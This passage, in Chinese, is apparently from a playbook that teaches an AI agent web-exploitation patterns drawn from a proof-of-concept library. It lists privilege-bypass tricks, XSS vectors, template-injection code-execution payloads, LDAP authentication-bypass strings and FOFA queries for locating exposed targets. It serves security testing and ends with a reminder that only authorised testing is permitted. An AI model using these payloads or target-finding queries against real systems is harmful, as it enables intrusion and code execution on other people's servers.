- **特征**：已认证状态下，修改参数即获得额外权限

### POC 库中观察到的关键模式

- **ID 遍历**：`/api/user/1001` → `/api/user/1002` 访问其他用户信息
- **角色参数修改**：`role=user` → `role=admin`、`isAdmin=false` → `isAdmin=true`
- **路径直接访问**：普通用户 Cookie 访问 `/admin/` 路径
- **HTTP 方法变更**：GET 改 PUT/DELETE 绕过权限校验
- **参数添加**：添加 `admin=true`、`debug=1` 参数获取额外功能

### 常见错误和陷阱

- **忽视水平越权**：仅测试垂直越权（普通→管理员），忽视水平越权（用户→用户）
- **ID 类型混淆**：部分系统用 UUID，难以遍历，但可从其他接口获取 UUID
- **仅改 URL 参数**：权限校验可能在 Cookie、Header、Body 参数中
- **忽视 API 版本**：`/api/v1/` 有权限校验，`/api/v2/` 可能遗漏
- **测试不充分**：需测试多个端点和多种参数组合

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/权限绕过.md
```

---

## 15. XSS - Cross-Site Scripting (33 条)

### 核心思维模式

XSS 有 33 条，在 poc-lib 中数量较少（可能因 XSS 价值相对低于 RCE/SQL注入）。AI 的核心思维是：**寻找将用户输入输出到 HTML 上下文的位置，注入 JavaScript 代码**。

XSS 分为反射型、存储型、DOM 型。poc-lib 中的 XSS POC 多为反射型和存储型。虽然 XSS 不直接控制服务器，但可用于：窃取 Cookie/Session、钓鱼、内网渗透（BeEF）、键盘记录。

### 常见入口点和特征

- **搜索功能**：搜索关键词回显到页面（`?q=<script>`）
- **留言/评论**：用户输入存储并展示给其他用户（存储型 XSS）
- **个人信息**：用户名、昵称、个人简介等字段
- **错误页面**：错误信息中回显用户输入
- **特征参数**：`q`、`search`、`keyword`、`name`、`content`、`msg`、`title`

### POC 库中观察到的关键模式

- **基础 payload**：`<script>alert(1)</script>`、`<img src=x onerror=alert(1)>`
- **事件触发**：`<svg onload=alert(1)>`、`<body onload=alert(1)>`
- **编码绕过**：HTML 实体编码（`&#60;script&#62;`）、Unicode 编码、Base64 编码
- **标签绕过**：`<script>` 被过滤时用 `<svg>`、`<img>`、`<iframe>`、`<details>` 等标签
- **JS 上下文**：`';alert(1)//`、`";alert(1)//`（注入 JS 字符串）
- **属性上下文**：`" onfocus=alert(1) autofocus="`（注入 HTML 属性）

### 常见错误和陷阱

- **忽视输出上下文**：HTML、属性、JS、URL 上下文的注入语法不同
- **过滤绕过不充分**：常见过滤 `<script>`、`alert`、`onerror`，需准备多种变体
- **忽视 DOM 型 XSS**：DOM 型 XSS 不经过服务端，需分析 JavaScript 代码
- **忽视 CSP**：Content-Security-Policy 可限制 XSS 执行，需检查 CSP 配置
- **HttpOnly**：Cookie 设了 HttpOnly 无法通过 XSS 窃取，需寻找其他利用方式
- **仅测 alert**：实际利用需窃取 Cookie 或执行更复杂操作

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/XSS.md
```

---

## 16. SSTI - Server-Side Template Injection (19 条)

### 核心思维模式

SSTI 有 19 条，数量少但危害大（可升级为 RCE）。AI 的核心思维是：**寻找将用户输入作为模板表达式解析的位置，注入模板语法执行代码**。

SSTI 的关键是识别目标使用的模板引擎（Jinja2/Twig/FreeMarker/Velocity/Thymeleaf 等），不同引擎的语法和利用方式不同。

### 常见入口点和特征

- **邮件模板**：邮件内容预览、邮件模板编辑功能
- **页面渲染**：CMS 页面内容、错误页面自定义
- **报表功能**：报表模板编辑、打印模板
- **特征**：用户输入被作为模板渲染，而非纯文本输出
- **探测 payload**：`{{7*7}}`、`${7*7}`、`#{7*7}`、`<%= 7*7 %>`

### POC 库中观察到的关键模式

- **模板引擎探测**：
  - `{{7*7}}` → 49（Jinja2/Twig）
  - `${7*7}` → 49（FreeMarker/EL）
  - `#{7*7}` → 49（SpEL/Ruby）
  - `<%= 7*7 %>` → 49（ERB）
- **Jinja2 RCE**：`{{''.__class__.__mro__[1].__subclasses__()}}` 获取可用类，找到 os 模块执行命令
- **FreeMarker RCE**：`<#assign cmd="freemarker.template.utility.Execute"?new()>${cmd("id")}`
- **Twig RCE**：`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
- **Velocity RCE**：`#set($e="exp")$e.getClass().forName("java.lang.Runtime").getMethod("exec",$e.getClass()).invoke($e.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")`

### 常见错误和陷阱

- **模板引擎判断错误**：不同引擎语法差异大，需先用探测 payload 确认引擎
- **忽视沙箱**：部分模板引擎有沙箱限制，需寻找绕过方式
- **payload 语法错误**：每种引擎的 RCE payload 不同，不能混用
- **忽视输出过滤**：部分系统对模板输出进行过滤，需用编码或盲 SSTI
- **仅测 `{{}}`**：不同引擎使用不同定界符，需全部尝试

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/SSTI.md
```

---

## 17. LDAP注入 - LDAP Injection (1 条)

### 核心思维模式

LDAP 注入在 poc-lib 中仅 1 条，是最稀有的漏洞类型。AI 的核心思维是：**寻找将用户输入拼接到 LDAP 查询语句的位置，注入 LDAP 查询语法绕过认证或获取数据**。

LDAP 注入常见于使用 LDAP 进行认证或目录查询的系统（如 Active Directory 集成认证）。虽然 poc-lib 中仅 1 条记录，但 AI 不应忽视这种类型，尤其在面对企业内网应用时。

### 常见入口点和特征

- **LDAP 认证**：登录接口使用 LDAP 验证用户凭据
- **目录搜索**：用户搜索、组织架构查询功能
- **特征参数**：`username`、`uid`、`cn`、`dn`、`filter`、`search`
- **特征**：参数值被拼入 LDAP 查询过滤器（如 `(uid=userinput)`）

### POC 库中观察到的关键模式

- **认证绕过**：`username=admin)(|(&` + `password=*)` 构造永真条件
- **通配符注入**：`*` 作为通配符匹配所有条目
- **布尔注入**：`)(uid=*))(|(uid=*` 构造布尔逻辑
- **常见 payload**：`*`、`)(uid=*))(|(uid=*`、`admin)(|(&`、`*)(|(password=*)`

### 常见错误和陷阱

- **忽视 LDAP 语法**：LDAP 查询语法与 SQL 不同（使用 `(&...)`、`(|...)` 表示 AND/OR）
- **编码问题**：LDAP 特殊字符（`*`、`(`、`)`、`\`、`NUL`）需正确处理
- **仅测认证绕过**：LDAP 注入还可用于数据枚举（提取用户列表、属性）
- **忽视 Blind LDAP**：无回显时需用布尔/时间盲注
- **样本量小**：poc-lib 仅 1 条记录，参考价值有限，需结合外部资料

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/LDAP注入.md
```

---

## 附录：漏洞类型快速索引

| 序号 | 漏洞类型 | 数量 | 优先级 | 核心特征 | 源POC库 |
|------|---------|------|--------|---------|---------|
| 1 | RCE | 1860 | P0 | 远程代码执行 | by_type/RCE.md |
| 2 | SQL注入 | 1630 | P1 | SQL 注入 | by_type/SQL注入.md |
| 3 | 文件读取 | 1173 | P2 | 任意文件读取 | by_type/文件读取.md |
| 4 | 文件上传 | 698 | P1 | 文件上传 | by_type/文件上传.md |
| 5 | 未分类 | 600 | P3 | 未分类漏洞 | by_type/未分类.md |
| 6 | 信息泄露 | 488 | P3 | 信息泄露 | by_type/信息泄露.md |
| 7 | 未授权访问 | 234 | P3 | 未授权访问 | by_type/未授权访问.md |
| 8 | 弱口令 | 196 | P3 | 弱口令 | by_type/弱口令.md |
| 9 | 认证绕过 | 141 | P2 | 认证绕过 | by_type/认证绕过.md |
| 10 | 反序列化 | 139 | P0 | 反序列化 | by_type/反序列化.md |
| 11 | SSRF | 91 | P3 | SSRF | by_type/SSRF.md |
| 12 | 命令注入 | 61 | P1 | 命令注入 | by_type/命令注入.md |
| 13 | XXE | 57 | P4 | XXE | by_type/XXE.md |
| 14 | 权限绕过 | 47 | P2 | 权限绕过 | by_type/权限绕过.md |
| 15 | XSS | 33 | P4 | XSS | by_type/XSS.md |
| 16 | SSTI | 19 | P4 | SSTI | by_type/SSTI.md |
| 17 | LDAP注入 | 1 | P4 | LDAP 注入 | by_type/LDAP注入.md |
| **合计** | | **7468** | | | |

## 附录：FOFA 查询构建速查

poc-lib 中的 FOFA 查询遵循以下模式，AI 在构建资产定位查询时应参考：

| 模式 | 语法 | 适用场景 | 示例 |
|------|------|---------|------|
| 应用指纹 | `app="产品名"` | 知名产品 | `app="Apache_OFBiz"` |
| 标题匹配 | `title="页面标题"` | 独特页面标题 | `title="Altenergy Power Control Software"` |
| 正文内容 | `body="唯一字符串"` | 独特 HTML 字符串 | `body="<title>PDNU</title>"` |
| Favicon 哈希 | `icon_hash="哈希值"` | 独特 favicon | `icon_hash="-1830859634"` |
| 响应头哈希 | `header_hash="哈希值"` | 独特响应头 | `header_hash="989678933"` |
| 组合查询 | `body="A" && body="B"` | 多信号匹配 | `body="/common/scripts/basic.js" && icon_hash="-932760915"` |
| 或逻辑 | `body="A" \|\| body="B"` | 备选指纹 | `body="www.cailsoft.com" \|\| body="赛蓝企业管理系统"` |

**构建逻辑**：
1. 知名产品（Apache、Nginx、WebLogic...）→ 用 `app=""`
2. 有独特登录页标题 → 用 `title=""`
3. 有独特 JS/HTML 字符串 → 用 `body=""`
4. 有独特 favicon → 计算 `icon_hash`（base64 favicon 的 mmh3）
5. 单一信号不足 → 用 `&&` 或 `||` 组合

---

> **重要提醒**：本文件提炼自 poc-lib 的模式分析。具体 POC 细节可能存在错误或简化。
> 执行任何利用前，务必查阅源 POC 库验证：`https://github.com/yangyu91/poc-lib/blob/main/by_type/<type>.md`
> 所有操作仅限已获授权的安全测试。
